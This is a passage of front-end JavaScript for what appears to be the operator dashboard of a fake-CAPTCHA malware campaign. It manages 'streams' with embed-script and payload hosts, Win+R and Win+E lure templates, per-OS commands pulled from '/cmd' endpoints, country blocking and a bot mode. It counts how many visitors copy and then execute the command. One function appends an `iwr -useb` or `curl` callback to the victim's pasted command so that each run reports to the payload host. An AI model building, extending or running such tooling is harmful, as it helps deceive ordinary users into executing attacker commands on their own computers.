        el.innerHTML = `<span class="home-status-empty">${escHtml(t('home_status_empty'))}</span>`;
        return;
    }
    el.innerHTML = chips.map(txt => `<span class="home-status-chip">${escHtml(txt)}</span>`).join('');
}
async function loadHome() {
    try {
        const res = await fetch(`${STATS_API}?action=home`, FETCH_OPTS);
        const data = await res.json();
        if (!res.ok || data.error)
            throw new Error(data.error || ('HTTP ' + res.status));
        renderHomeStatus(data.stream_count || 0, data.pending_count || 0);
    }
    catch (e) {
        const el = document.getElementById('homeStatus');
        if (el)
            el.innerHTML = `<span class="home-status-empty">${escHtml(e.message || t('error_load'))}</span>`;
    }
}
function goTab(name) {
    const btn = [...document.querySelectorAll('.tab-btn')].find(b => (b.getAttribute('onclick') || '').includes(`'${name}'`));
    switchTab(name, btn || null);
}
// @ts-nocheck
function focusStreamCard(streamPath) {
    const sp = String(streamPath || '');
    if (!sp)
        return;
    const card = document.querySelector(`.stream-card[data-stream-path="${CSS.escape(sp)}"]`);
    if (!card)
        return;
    card.classList.add('is-just-created');
    card.scrollIntoView({ behavior: 'smooth', block: 'center' });
    setTimeout(() => card.classList.remove('is-just-created'), 1400);
}
async function loadStreams() {
    try {
        const res = await fetch(`${STATS_API}?action=streams`, FETCH_OPTS);
        const data = await res.json();
        if (!res.ok || data.error) {
            throw new Error(data.error || ('HTTP ' + res.status));
        }
        const available = data.available || [];
        renderStreams(data.streams || [], available);
        fillStreamFileSelect(available);
        if (window._focusStreamPath) {
            const path = window._focusStreamPath;
            window._focusStreamPath = null;
            requestAnimationFrame(() => focusStreamCard(path));
        }
    }
    catch (e) {
        document.getElementById('streamsGrid').innerHTML =
            emptyStateHtml({ title: t('error'), sub: String(e.message || e) });
    }
}
function fillStreamFileSelect(files) {
    const sel = document.getElementById('newStreamFile');
    if (!sel)
        return;
    const none = `<option value="__none__">${escHtml(t('stream_no_file'))}</option>`;
    const opts = (files || []).map(f => {
        const busy = f.stream_path ? ' (' + t('occupied', { path: f.stream_path }) + ')' : '';
        return `<option value="${escAttr(f.token)}">${escHtml(f.label || f.token.slice(0, 16) + '…')}${busy}</option>`;
    });
    sel.innerHTML = none + opts.join('');
    if (files && files.length) {
        const free = files.find(f => !f.stream_path);
        sel.value = free ? free.token : files[0].token;
    }
    else {
        sel.value = '__none__';
    }
    updateStreamPreview();
    refreshCustomSelect(sel);
}
function updateStreamPreview() {
    const name = (document.getElementById('newStreamName')?.value || 'proliv33')
        .replace(/[^a-zA-Z0-9_-]/g, '') || 'proliv33';
    const el = document.getElementById('newStreamPreview');
    const hosts = streamHosts(_newStreamSelectedDomains);
    if (el)
        el.textContent = `${originForHost(hosts.embed)}/${name}/api`;
}
function randomStreamName() {
    const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
    let s = '';
    for (let i = 0; i < 10; i++)
        s += chars[Math.floor(Math.random() * chars.length)];
    const input = document.getElementById('newStreamName');
    if (input)
        input.value = s;
    updateStreamPreview();
}
function streamStatusBadge(s) {
    const enabled = +s.stream_enabled !== 0;
    const subActive = +s.active;
    const exists = +s.file_exists || +s.no_file;
    if (!enabled)
        return { state: 'paused', cls: 'badge-paused', pill: 'is-paused', txt: t('stream_paused') };
    if (subActive && exists)
        return { state: 'on', cls: 'badge-active', pill: 'is-on', txt: t('stream_active') };
    return { state: 'off', cls: 'badge-inactive', pill: 'is-off', txt: t('stream_inactive') };
}
function streamStatusPillHtml(s) {
    const b = streamStatusBadge(s);
    return `<span class="status-pill ${b.pill}"><span class="status-dot" aria-hidden="true"></span><span class="status-txt">${escHtml(b.txt)}</span></span>`;
}
function getStreamByToken(token) {
    const tok = String(token);
    return (window._lastStreamsList || []).find(x => String(x.token) === tok)
        || (window._lastFilesList || []).find(x => String(x.token) === tok && (x.stream_path || '').trim());
}
function streamHostChipsHtml(s) {
    const hosts = streamHosts(s.domain_ids || [], s.payload_host, s.embed_host);
    const split = hosts.embed !== hosts.payload;
    return `<div class="stream-host-chips">
    <span class="host-chip"><i>script</i>${escHtml(hosts.embed)}</span>
    <span class="host-chip${split ? ' host-chip-payload' : ''}"><i>payload</i>${escHtml(hosts.payload)}</span>
  </div>`;
}
function streamSettingsBtnHtml(tok) {
    return `
    <div class="stream-card-foot">
      <button type="button" class="btn-copy-embed" data-copy-embed data-token="${escAttr(tok)}">
        ${escHtml(t('copy_embed'))}
      </button>
      <button type="button" class="btn-stream-settings" data-stream-settings data-token="${escAttr(tok)}">
        <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" aria-hidden="true">
          <circle cx="12" cy="12" r="3"/><path d="M12 1v2M12 21v2M4.22 4.22l1.42 1.42M18.36 18.36l1.42 1.42M1 12h2M21 12h2M4.22 19.78l1.42-1.42M18.36 5.64l1.42-1.42"/>
        </svg>
        ${escHtml(t('stream_settings_btn'))}
      </button>
    </div>`;
}
function renderStreams(list, available = []) {
    window._lastStreamsList = list;
    document.getElementById('cntStreams').textContent = list.length;
    const grid = document.getElementById('streamsGrid');
    if (!list.length) {
        grid.innerHTML = emptyStateHtml({
            title: t('no_streams'),
            sub: t('empty_streams_sub'),
            actionLabel: t('empty_streams_cta'),
            actionOnclick: 'focusStreamCreateForm()',
            icon: '<svg viewBox="0 0 24 24"><path d="M10 13a5 5 0 0 0 7.54.54l3-3a5 5 0 0 0-7.07-7.07l-1.72 1.71"/><path d="M14 11a5 5 0 0 0-7.54-.54l-3 3a5 5 0 0 0 7.07 7.07l1.71-1.71"/></svg>',
        });
        return;
    }
    grid.innerHTML = list.map((s, i) => {
        const tok = String(s.token);
        const sp = String(s.stream_path || '');
        const last = s.last_hit ? timeAgo(s.last_hit) : '—';
        return `
      <div class="stream-card tab-item-in" data-stream-path="${escAttr(sp)}" data-token="${escAttr(tok)}" style="--i:${i}">
        <div class="entity-card-top">
          <div class="entity-icon">${streamCardIcon()}</div>
          <div class="entity-body">
            <div class="stream-card-name">${escHtml(sp)}</div>
            <div class="stream-card-file">${escHtml(+s.no_file ? t('stream_no_file_label') : (s.label || '—'))}</div>
          </div>
          ${streamStatusPillHtml(s)}
        </div>
        <div class="stream-card-stats">
          <span><b>${s.views || 0}</b> ${escHtml(t('stat_views'))}</span>
          <span><b>${s.copies || 0}</b> ${escHtml(t('stat_copies'))}</span>
          <span><b>${s.executes || 0}</b> ${escHtml(t('stat_exec'))}</span>
          <span>${s.conv_copy || 0}% / ${s.conv_exec || 0}%</span>
        </div>
        ${streamHostChipsHtml(s)}
        <div class="stream-card-meta">${escHtml(t('last_hit'))} ${last}</div>
        ${streamSettingsBtnHtml(tok)}
      </div>`;
    }).join('');
}
function escAttr(s) {
    return String(s).replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/'/g, '&#39;');
}
function showHealthPending(el) {
    el.innerHTML = `
    <div class="health-pending">
      <span class="health-spinner"></span>
      <span class="health-pulse-text">${escHtml(t('health_checking'))}</span>
    </div>
    <div class="health-bar"><div class="health-bar-inner"></div></div>`;
}
function initStreamGridActions() {
    if (document._streamActionsBound)
        return;
    document._streamActionsBound = true;
    document.addEventListener('click', e => {
        const copyBtn = e.target.closest('[data-copy-embed]');
        if (copyBtn) {
            e.preventDefault();
            const s = getStreamByToken(copyBtn.dataset.token);
            if (!s)
                return;
            const hosts = streamHosts(s.domain_ids || [], s.payload_host, s.embed_host);
            const src = s.embed_src || embedScriptSrc(s.token, s.stream_path, s.pastebin_loader_raw || '', hosts.embed);
            copyText(buildScriptTag(src));
            const orig = copyBtn.textContent;
            copyBtn.textContent = '✓';
            setTimeout(() => { copyBtn.textContent = orig; }, 1400);
            return;
        }
        const openBtn = e.target.closest('[data-stream-settings]');
        if (openBtn) {
            e.preventDefault();
            openStreamSettings(openBtn.dataset.token);
            return;
        }
    });
}
let _streamSettingsCtx = null;
const STREAM_SETTINGS_PANELS = ['general', 'captcha', 'links', 'commands', 'geo', 'domains'];
function switchStreamSettingsPanel(panelId) {
    const id = STREAM_SETTINGS_PANELS.includes(panelId) ? panelId : 'general';
    document.querySelectorAll('.stream-settings-tab').forEach(btn => {
        const on = btn.dataset.panel === id;
        btn.classList.toggle('active', on);
        btn.setAttribute('aria-selected', on ? 'true' : 'false');
    });
    document.querySelectorAll('.stream-settings-panel').forEach(panel => {
        const on = panel.dataset.panel === id;
        panel.classList.toggle('active', on);
        panel.hidden = !on;
    });
    const layout = document.getElementById('streamSettingsLayout');
    if (layout)
        layout.classList.toggle('is-captcha-tab', id === 'captcha');
    const hint = document.getElementById('streamSettingsNavHint');
    if (hint) {
        hint.textContent = t('stream_nav_hint_' + id) || '';
        // retrigger fade-in animation
        hint.style.animation = 'none';
        void hint.offsetWidth;
        hint.style.animation = '';
    }
    positionStreamSettingsNavIndicator();
    if (id === 'captcha')
        scheduleStreamTemplatePreview(false);
}
// iOS segmented-control sliding indicator
function positionStreamSettingsNavIndicator() {
    const nav = document.querySelector('#streamSettingsModal .stream-settings-nav');
    if (!nav)
        return;
    const active = nav.querySelector('.stream-settings-tab.active');
    if (!active) {
        nav.style.setProperty('--nav-op', '0');
        return;
    }
    // Wait one frame so layout is settled (esp. after modal open / resize)
    requestAnimationFrame(() => {
        const nRect = nav.getBoundingClientRect();
        const aRect = active.getBoundingClientRect();
        if (!aRect.width) {
            nav.style.setProperty('--nav-op', '0');
            return;
        }
        nav.style.setProperty('--nav-x', (aRect.left - nRect.left) + 'px');
        nav.style.setProperty('--nav-w', aRect.width + 'px');
        nav.style.setProperty('--nav-op', '1');
    });
}
function bindStreamSettingsNav() {
    if (bindStreamSettingsNav._done)
        return;
    bindStreamSettingsNav._done = true;
    document.querySelectorAll('.stream-settings-tab').forEach(btn => {
        btn.addEventListener('click', () => switchStreamSettingsPanel(btn.dataset.panel || 'general'));
    });
    // Reposition indicator on window resize
    window.addEventListener('resize', () => {
        const modal = document.getElementById('streamSettingsModal');
        if (modal && !modal.classList.contains('hidden'))
            positionStreamSettingsNavIndicator();
    });
    // Bind sliders live-fill (gradient trick) & value pop animation
    bindStreamSettingsSliders();
}
// Value-chip pop animation on slider drag (fill gradient is handled by syncRangeFill via --pct)
function bindStreamSettingsSliders() {
    const ids = [
        ['streamSettingsBlur', 'streamSettingsBlurVal'],
        ['streamSettingsOverlay', 'streamSettingsOverlayVal'],
        ['streamSettingsRadius', 'streamSettingsRadiusVal'],
        ['streamSettingsShadow', 'streamSettingsShadowVal'],
    ];
    ids.forEach(([sliderId, valId]) => {
        const s = document.getElementById(sliderId);
        if (!s || s._ssPopBound)
            return;
        s._ssPopBound = true;
        s.addEventListener('input', () => {
            const v = document.getElementById(valId);
            if (!v)
                return;
            v.classList.add('is-changing');
            clearTimeout(v._popTimer);
            v._popTimer = setTimeout(() => v.classList.remove('is-changing'), 220);
        });
    });
}
function updateStreamSettingsPowerUi(enabled, animate = false) {
    const on = !!enabled;
    const lbl = document.getElementById('streamSettingsPowerLabel');
    if (lbl) {
        const next = on ? t('stream_power_on') : t('stream_power_off');
        if (animate && lbl.textContent !== next) {
            lbl.classList.remove('is-switching');
            void lbl.offsetWidth;
            lbl.classList.add('is-switching');
        }
        lbl.textContent = next;
    }
    const badgeEl = document.getElementById('streamSettingsBadge');
    const txtEl = document.getElementById('streamSettingsBadgeTxt');
    if (badgeEl && txtEl) {
        let badge;
        if (!on) {
            badge = { pill: 'is-paused', txt: t('stream_paused') };
        }
        else {
            const s = _streamSettingsCtx ? getStreamByToken(_streamSettingsCtx.token) : null;
            badge = streamStatusBadge(s ? { ...s, stream_enabled: 1 } : {
                stream_enabled: 1,
                active: 1,
                file_exists: 1,
            });
        }
        const changed = txtEl.textContent !== badge.txt || !badgeEl.classList.contains(badge.pill);
        badgeEl.classList.remove('is-on', 'is-paused', 'is-off', 'is-morphing');
        badgeEl.classList.add(badge.pill);
        txtEl.textContent = badge.txt;
        if (animate && changed) {
            void badgeEl.offsetWidth;
            badgeEl.classList.add('is-morphing');
            clearTimeout(badgeEl._morphTimer);
            badgeEl._morphTimer = setTimeout(() => badgeEl.classList.remove('is-morphing'), 560);
        }
    }
}
function updateStreamSettingsBotUi(enabled, animate = false, canUse) {
    const can = canUse !== undefined
        ? !!canUse
        : (_streamSettingsCtx ? +_streamSettingsCtx.can_use_bots !== 0 : false);
    const on = !!enabled && can;
    const lbl = document.getElementById('streamSettingsBotLabel');
    const hint = document.getElementById('streamSettingsBotHint');
    const card = document.getElementById('streamSettingsBotCard');
    const next = !can ? t('stream_bot_mode_off') : (on ? t('stream_bot_mode_on') : t('stream_bot_mode_off'));
    if (lbl) {
        if (animate && lbl.textContent !== next) {
            lbl.classList.remove('is-switching');
            void lbl.offsetWidth;
            lbl.classList.add('is-switching');
        }
        lbl.textContent = next;
    }
    if (hint)
        hint.textContent = can ? t('stream_bot_mode_hint') : t('stream_bot_mode_locked');
    if (card) {
        card.classList.toggle('is-locked', !can);
        card.classList.toggle('is-on-bots', on);
    }
    const winEl = document.getElementById('streamSettingsCmdWin');
    if (winEl) {
        winEl.disabled = on;
        winEl.placeholder = on ? t('stream_cmd_windows_ph_bots') : t('stream_cmd_windows_ph');
    }
}
let _streamTplCache = null;
let _streamLookCache = { builtin: [], presets: [] };
let _lookSelectSilent = false;
const STREAM_ACCENT_PRESETS = ['#4285f4', '#0078d4', '#f6821f', '#00a86b', '#1a73e8', '#ea4335', '#9c27b0', '#111111'];
async function fetchStreamTemplates(force) {
    if (_streamTplCache && !force)
        return _streamTplCache;
    try {
        const res = await fetch(`${STATS_API}?action=templates`, FETCH_OPTS);
        const data = await res.json();
        _streamTplCache = Array.isArray(data.templates) ? data.templates : [];
    }
    catch (e) {
        if (!_streamTplCache)
            _streamTplCache = [];
    }
    return _streamTplCache;
}
async function fetchLookPresets(force) {
    if (!force && (_streamLookCache.builtin.length || _streamLookCache.presets.length)) {
        return _streamLookCache;
    }
    try {
        const res = await fetch(`${STATS_API}?action=look_presets`, FETCH_OPTS);
        const data = await res.json();
        _streamLookCache = {
            builtin: data.builtin || [],
            presets: data.presets || [],
        };
    }
    catch (e) {
        if (!_streamLookCache.builtin.length) {
            _streamLookCache = { builtin: [], presets: [] };
        }
    }
    return _streamLookCache;
}
function fillStreamTplSelect(templates, selectedId) {
    _fillTplSelect('streamSettingsTpl', templates, selectedId, t('tpl_default'));
}
function fillStreamTplOsSelects(templates, s) {
    _fillTplSelect('streamSettingsTplWindows', templates, s.template_id_windows, t('tpl_use_general'));
    _fillTplSelect('streamSettingsTplMacos', templates, s.template_id_macos, t('tpl_use_general'));
    _fillTplSelect('streamSettingsTplLinux', templates, s.template_id_linux, t('tpl_use_general'));
}
function _fillTplSelect(elId, templates, selectedId, defaultLabel) {
    const sel = document.getElementById(elId);
    if (!sel)
        return;
    const cur = selectedId != null && selectedId !== '' ? String(selectedId) : '';
    let html = `<option value="">${escHtml(defaultLabel)}</option>`;
    (templates || []).forEach(tpl => {
        const id = String(tpl.id);
        const tag = +tpl.is_preset ? '' : (tpl.mine ? ` · ${t('stream_tpl_mine')}` : '');
        html += `<option value="${escAttr(id)}">${escHtml(tpl.name || t('tpl_untitled'))}${escHtml(tag)}</option>`;
    });
    sel.innerHTML = html;
    sel.value = cur;
    if (cur && sel.value !== cur)
        sel.value = '';
    refreshCustomSelect(sel);
}
function fillLookPresetSelect(keepId) {
    const sel = document.getElementById('streamSettingsLook');
    if (!sel)
        return;
    const cur = keepId != null ? String(keepId) : String(sel.value || '');
    let html = `<option value="">${escHtml(t('stream_look_pick'))}</option>`;
    (_streamLookCache.builtin || []).forEach(p => {
        html += `<option value="${escAttr(p.id)}">${escHtml(p.name)} · ${escHtml(t('stream_look_builtin'))}</option>`;
    });
    (_streamLookCache.presets || []).forEach(p => {
        html += `<option value="${escAttr(p.id)}">${escHtml(p.name)} · ${escHtml(t('stream_look_mine'))}</option>`;
    });
    _lookSelectSilent = true;
    sel.innerHTML = html;
    if (cur && [...sel.options].some(o => o.value === cur))
        sel.value = cur;
    else
        sel.value = '';
    refreshCustomSelect(sel);
    updateLookSaveButtonLabel();
    setTimeout(() => { _lookSelectSilent = false; }, 0);
}
function findLookPreset(id) {
    const all = [...(_streamLookCache.builtin || []), ...(_streamLookCache.presets || [])];
    return all.find(p => String(p.id) === String(id)) || null;
}
function renderAccentSwatches(active) {
    const box = document.getElementById('streamSettingsSwatches');
    if (!box)
        return;
    const a = String(active || '#4285f4').toLowerCase();
    box.innerHTML = STREAM_ACCENT_PRESETS.map(c => `<button type="button" class="stream-accent-swatch${c === a ? ' is-active' : ''}" data-accent="${escAttr(c)}" style="background:${escAttr(c)}" title="${escAttr(c)}"></button>`).join('');
}
function setAccentUi(accent) {
    const a = /^#[0-9a-fA-F]{6}$/.test(String(accent || '')) ? String(accent).toLowerCase() : '#4285f4';
    const accEl = document.getElementById('streamSettingsAccent');
    const hexEl = document.getElementById('streamSettingsAccentHex');
    if (accEl)
        accEl.value = a;
    if (hexEl && document.activeElement !== hexEl)
        hexEl.value = a;
    renderAccentSwatches(a);
}
function syncRangeFill(el) {
    if (!el)
        return;
    const min = Number(el.min || 0);
    const max = Number(el.max || 100);
    const val = Number(el.value);
    const pct = max === min ? 0 : ((val - min) / (max - min)) * 100;
    const pctStr = pct + '%';
    el.style.setProperty('--pct', pctStr);
    const wrap = el.closest('.dash-fader');
    if (wrap) {
        wrap.style.setProperty('--pct', pctStr);
        wrap.style.setProperty('--p', String(pct / 100));
    }
}
function bindRangeFx(el) {
    if (!el || el._fxBound)
        return;
    el._fxBound = true;
    const wrap = el.closest('.dash-fader');
    const down = () => {
        el.classList.add('is-drag');
        wrap?.classList.add('is-drag');
    };
    const up = () => {
        el.classList.remove('is-drag');
        wrap?.classList.remove('is-drag');
    };
    el.addEventListener('pointerdown', down);
    window.addEventListener('pointerup', up);
    window.addEventListener('pointercancel', up);
}
function syncStreamRanges() {
    ['streamSettingsBlur', 'streamSettingsOverlay', 'streamSettingsRadius', 'streamSettingsShadow']
        .forEach(id => {
        const el = document.getElementById(id);
        bindRangeFx(el);
        syncRangeFill(el);
    });
}
function applyThemeToStreamUi(theme, opts = {}) {
    const th = theme || {};
    const keepExtra = !!opts.keepExtra;
    const blurRaw = Number(th.blur);
    const blur = Math.max(0, Math.min(40, Number.isFinite(blurRaw) ? blurRaw : 12));
    const ovRaw = Number(th.overlay);
    const overlayPct = Math.round(Math.max(0, Math.min(0.95, Number.isFinite(ovRaw) ? ovRaw : 0.45)) * 100);
    const cur = keepExtra ? readThemeFromStreamUi() : null;
    const radius = th.radius !== undefined && th.radius !== null
        ? Math.max(0, Math.min(28, parseInt(th.radius, 10) || 0))
        : (cur ? cur.radius : 3);
    const shadow = th.shadow !== undefined && th.shadow !== null
        ? Math.max(0, Math.min(40, parseInt(th.shadow, 10) || 0))
        : (cur ? cur.shadow : 12);
    const blurEl = document.getElementById('streamSettingsBlur');
    const ovEl = document.getElementById('streamSettingsOverlay');
    const radEl = document.getElementById('streamSettingsRadius');
    const shEl = document.getElementById('streamSettingsShadow');
    if (blurEl)
        blurEl.value = String(blur);
    if (ovEl)
        ovEl.value = String(overlayPct);
    if (radEl)
        radEl.value = String(radius);
    if (shEl)
        shEl.value = String(shadow);
    const bv = document.getElementById('streamSettingsBlurVal');
    const ov = document.getElementById('streamSettingsOverlayVal');
    const rv = document.getElementById('streamSettingsRadiusVal');
    const sv = document.getElementById('streamSettingsShadowVal');
    if (bv)
        bv.textContent = String(blur);
    if (ov)
        ov.textContent = overlayPct + '%';
    if (rv)
        rv.textContent = String(radius);
    if (sv)
        sv.textContent = String(shadow);
    const ray = document.getElementById('streamSettingsShowRay');
    const brand = document.getElementById('streamSettingsShowBrand');
    const note = document.getElementById('streamSettingsNote');
    if (ray) {
        ray.checked = th.show_ray !== undefined ? !!+th.show_ray : (cur ? !!cur.show_ray : true);
    }
    if (brand) {
        brand.checked = th.show_brand !== undefined ? !!+th.show_brand : (cur ? !!cur.show_brand : true);
    }
    if (note) {
        note.value = th.note !== undefined ? String(th.note || '') : (cur ? cur.note : '');
    }
    syncStreamNoteCount();
    setAccentUi(th.accent !== undefined ? th.accent : (cur ? cur.accent : '#4285f4'));
    syncStreamRanges();
}
function readThemeFromStreamUi() {
    const blurEl = document.getElementById('streamSettingsBlur');
    const ovEl = document.getElementById('streamSettingsOverlay');
    const accEl = document.getElementById('streamSettingsAccent');
    const radEl = document.getElementById('streamSettingsRadius');
    const shEl = document.getElementById('streamSettingsShadow');
    const note = String(document.getElementById('streamSettingsNote')?.value || '').trim().slice(0, 80);
    return {
        blur: Math.max(0, Math.min(40, parseInt(blurEl?.value ?? '12', 10) || 0)),
        overlay: Math.round(Math.max(0, Math.min(95, parseInt(ovEl?.value ?? '45', 10) || 0))) / 100,
        accent: String(accEl?.value || '#4285f4').toLowerCase(),
        radius: Math.max(0, Math.min(28, parseInt(radEl?.value ?? '3', 10) || 0)),
        shadow: Math.max(0, Math.min(40, parseInt(shEl?.value ?? '12', 10) || 0)),
        show_ray: document.getElementById('streamSettingsShowRay')?.checked ? 1 : 0,
        show_brand: document.getElementById('streamSettingsShowBrand')?.checked ? 1 : 0,
        show_note: note ? 1 : 0,
        note,
    };
}
function syncStreamNoteCount() {
    const el = document.getElementById('streamSettingsNote');
    const cnt = document.getElementById('streamSettingsNoteCount');
    if (!cnt)
        return;
    const n = String(el?.value || '').length;
    cnt.textContent = n + '/80';
    cnt.classList.toggle('is-full', n >= 80);
}
let _streamPreviewTimer = null;
let _streamPreviewSeq = 0;
function scheduleStreamTemplatePreview(immediate) {
    if (!_streamSettingsCtx)
        return;
    clearTimeout(_streamPreviewTimer);
    if (immediate) {
        refreshStreamTemplatePreview();
        return;
    }
    _streamPreviewTimer = setTimeout(() => refreshStreamTemplatePreview(), 280);
}
async function refreshStreamTemplatePreview() {
    const iframe = document.getElementById('streamTplPreview');
    const status = document.getElementById('streamTplPreviewStatus');
    if (!iframe || !_streamSettingsCtx)
        return;
    const theme = readThemeFromStreamUi();
    const tplId = document.getElementById('streamSettingsTpl')?.value || '';
    const params = new URLSearchParams({
        action: 'template_preview',
        template_id: tplId,
        blur: String(theme.blur),
        overlay: String(theme.overlay),
        accent: theme.accent,
        radius: String(theme.radius),
        shadow: String(theme.shadow),
        show_ray: theme.show_ray ? '1' : '0',
        show_brand: theme.show_brand ? '1' : '0',
        show_note: theme.show_note ? '1' : '0',
        note: theme.note || '',
    });
    const win = document.getElementById('streamSettingsCmdWin')?.value || '';
    const mac = document.getElementById('streamSettingsCmdMac')?.value || '';
    const lin = document.getElementById('streamSettingsCmdLinux')?.value || '';
    if (win)
        params.set('cmd_win', win.slice(0, 400));
    if (mac)
        params.set('cmd_mac', mac.slice(0, 400));
    if (lin)
        params.set('cmd_linux', lin.slice(0, 400));
    const tplName = ((_streamTplCache || []).find(x => String(x.id) === String(tplId)) || {}).name || '';
    if (/Win\+E/i.test(tplName))
        params.set('wine', '1');
    else if (/Win\+R/i.test(tplName))
        params.set('winr', '1');
    const seq = ++_streamPreviewSeq;
    const wrap = document.getElementById('streamTplPreviewWrap');
    if (status)
        status.textContent = t('stream_preview_loading');
    wrap?.classList.add('is-loading');
    try {
        const res = await fetch(`${STATS_API}?${params.toString()}`, FETCH_OPTS);
        const html = await res.text();
        if (seq !== _streamPreviewSeq)
            return;
        if (!res.ok)
            throw new Error('preview failed');
        iframe.srcdoc = html;
        if (status)
            status.textContent = '';
        wrap?.classList.remove('is-loading');
    }
    catch (e) {
        if (seq !== _streamPreviewSeq)
            return;
        if (status)
            status.textContent = t('stream_preview_error');
        wrap?.classList.remove('is-loading');
    }
}
function patchStreamThemeLocal(token, patch) {
    const lists = [window._lastStreamsList, window._lastFilesList].filter(Boolean);
    lists.forEach(list => {
        const row = list.find(x => String(x.token) === String(token));
        if (!row)
            return;
        if (patch.template_id !== undefined)
            row.template_id = patch.template_id;
        if (patch.template_id_windows !== undefined)
            row.template_id_windows = patch.template_id_windows;
        if (patch.template_id_macos !== undefined)
            row.template_id_macos = patch.template_id_macos;
        if (patch.template_id_linux !== undefined)
            row.template_id_linux = patch.template_id_linux;
        if (patch.template_name !== undefined)
            row.template_name = patch.template_name;
        if (patch.theme)
            row.theme = patch.theme;
        if (patch.platform_commands)
            row.platform_commands = patch.platform_commands;
        if (patch.static_ps_command !== undefined)
            row.static_ps_command = patch.static_ps_command;
        if (patch.success_redirect_url !== undefined)
            row.success_redirect_url = patch.success_redirect_url;
        if (patch.label !== undefined)
            row.label = patch.label;
        if (patch.file_ext !== undefined)
            row.file_ext = patch.file_ext;
        if (patch.file_exists !== undefined)
            row.file_exists = patch.file_exists;
        if (patch.file_size !== undefined)
            row.file_size = patch.file_size;
        if (patch.blocked_countries)
            row.blocked_countries = patch.blocked_countries;
        if (patch.bot_mode !== undefined)
            row.bot_mode = patch.bot_mode;
        if (patch.can_use_bots !== undefined)
            row.can_use_bots = patch.can_use_bots;
        if (patch.no_file !== undefined)
            row.no_file = patch.no_file;
    });
}
function executeTrackUrl(s) {
    const sp = String(s?.stream_path || s?.sp || _streamSettingsCtx?.sp || '');
    const token = String(s?.token || _streamSettingsCtx?.token || '');
    const hosts = streamHosts(s?.domain_ids || _streamSelectedDomains || []);
    const payloadHost = s?.payload_host || _streamSettingsCtx?.payloadHost || hosts.payload;
    const id = sp || token;
    if (!id)
        return '';
    return originForHost(payloadHost) + '/x/' + id;
}
function executeTrackSnippet(os, url) {
    if (!url)
        return '';
    if (os === 'windows')
        return `; iwr -useb '${url}' | Out-Null`;
    return `; curl -fsS '${url}' >/dev/null`;
}
function fillOsTrackSnippets(s) {
    const url = executeTrackUrl(s || {});
    const set = (id, os) => {
        const el = document.getElementById(id);
        if (el)
            el.textContent = executeTrackSnippet(os, url);
    };
    set('streamSettingsTrackWin', 'windows');
    set('streamSettingsTrackMac', 'macos');
    set('streamSettingsTrackLinux', 'linux');
}
function injectTrackIntoCommand(cmd, snippet) {
    const s = String(cmd || '').replace(/\s+$/, '');
    const ping = String(snippet || '').trim();
    if (!ping)
        return s;
    if (/\/x\/[A-Za-z0-9_-]+/.test(s))
        return s;
    if (!s)
        return ping.replace(/^;\s*/, '');
    const last = s.slice(-1);
    if (last === '"' || last === "'")
        return s.slice(0, -1) + ' ' + ping + last;
    return s + ' ' + ping;
}
function streamCmdApiBase(s) {
    const sp = String(s?.stream_path || s?.sp || '');
    const token = String(s?.token || '');
    const payloadHost = s?.payload_host || streamHosts(s?.domain_ids || _streamSelectedDomains || []).payload;
    const origin = originForHost(payloadHost);
    if (!origin)
        return '';
    if (sp)
        return `${origin}/${sp}/cmd`;
    if (token)
        return `${origin}/cmd?t=${encodeURIComponent(token)}`;
    return '';
}
function isBadCmdResponse(text, status) {
    const s = String(text || '').trim();
    if (!status || status >= 400)
        return true;
    if (!s || s === 'gone' || s === 'not found')
        return true;
    if (/^\/\*|^<!DOCTYPE|^<html/i.test(s))
        return true;
    return false;
}
async function loadStreamPayloadCommands(s) {
    const base = streamCmdApiBase(s);
    const token = String(s?.token || _streamSettingsCtx?.token || '');
    if (!base || !token)
        return;
    const setTxt = (id, val) => {
        const el = document.getElementById(id);
        if (el)
            el.textContent = val || '—';
    };
    const loading = t('cmd_loading');
    [
        ['streamSettingsCmdWinx', 'cmdWinx'],
        ['streamSettingsCmdHex', 'cmdHex'],
        ['streamSettingsCmdWine', 'cmdWine'],
        ['streamSettingsCmdStatic', 'cmdStatic'],
    ].forEach(([elId]) => setTxt(elId, loading));
    const pairs = [
        ['streamSettingsCmdWinx', 'winx', 'cmdWinx'],
        ['streamSettingsCmdHex', 'winr', 'cmdHex'],
        ['streamSettingsCmdWine', 'wine', 'cmdWine'],
        ['streamSettingsCmdStatic', 'static', 'cmdStatic'],
    ];
    await Promise.all(pairs.map(async ([elId, type, ctxKey]) => {
        try {
            const res = await fetch(`${base}?type=${encodeURIComponent(type)}`, { cache: 'no-store', credentials: 'omit' });
            const text = (await res.text()).trim();
            if (_streamSettingsCtx && String(_streamSettingsCtx.token) !== token)
                return;
            if (isBadCmdResponse(text, res.status))
                throw new Error(String(res.status));
            setTxt(elId, text);
            if (_streamSettingsCtx)
                _streamSettingsCtx[ctxKey] = text;
        }
        catch {
            if (_streamSettingsCtx && String(_streamSettingsCtx.token) !== token)
                return;
            setTxt(elId, t('cmd_fetch_err'));
            if (_streamSettingsCtx)
                _streamSettingsCtx[ctxKey] = '';
        }
    }));
}
function paintStreamStatsShare(share, host) {
    const urlEl = document.getElementById('streamSettingsStats');
    const keyEl = document.getElementById('streamSettingsStatsKey');
    const keyRow = document.getElementById('streamStatsKeyRow');
    const copyBtn = document.getElementById('streamSettingsCopyStats');
    const rotateBtn = document.getElementById('streamSettingsRotateStats');
    const createBtn = document.getElementById('streamSettingsCreateStats');
    const path = String(share?.url_path || '');
    const key = String(share?.key_display || share?.access_key || '');
    const url = path ? `${originForHost(host)}/${path.replace(/^\//, '')}` : '';
    if (_streamSettingsCtx) {
        _streamSettingsCtx.statsUrl = url;
        _streamSettingsCtx.statsKey = key;
        _streamSettingsCtx.statsKeyShown = false;
    }
    if (urlEl)
        urlEl.textContent = url || t('stats_share_none');
    if (keyRow)
        keyRow.hidden = !key;
    if (keyEl) {
        keyEl.textContent = key ? '••••-••••-••••' : '';
        keyEl.dataset.real = key;
    }
    if (copyBtn)
        copyBtn.hidden = !url;
    if (rotateBtn)
        rotateBtn.hidden = !url;
    if (createBtn)
        createBtn.hidden = !!url;
}
async function loadStreamStatsShare(token, host) {
    try {
        const res = await fetch(`${STATS_API}?action=stream_stats_share&token=${encodeURIComponent(token)}`, FETCH_OPTS);
        const data = await readResJson(res);
        if (_streamSettingsCtx && String(_streamSettingsCtx.token) !== String(token))
            return;
        if (!res.ok || !data.ok)
            throw new Error('share');
        paintStreamStatsShare(data, host);
    }
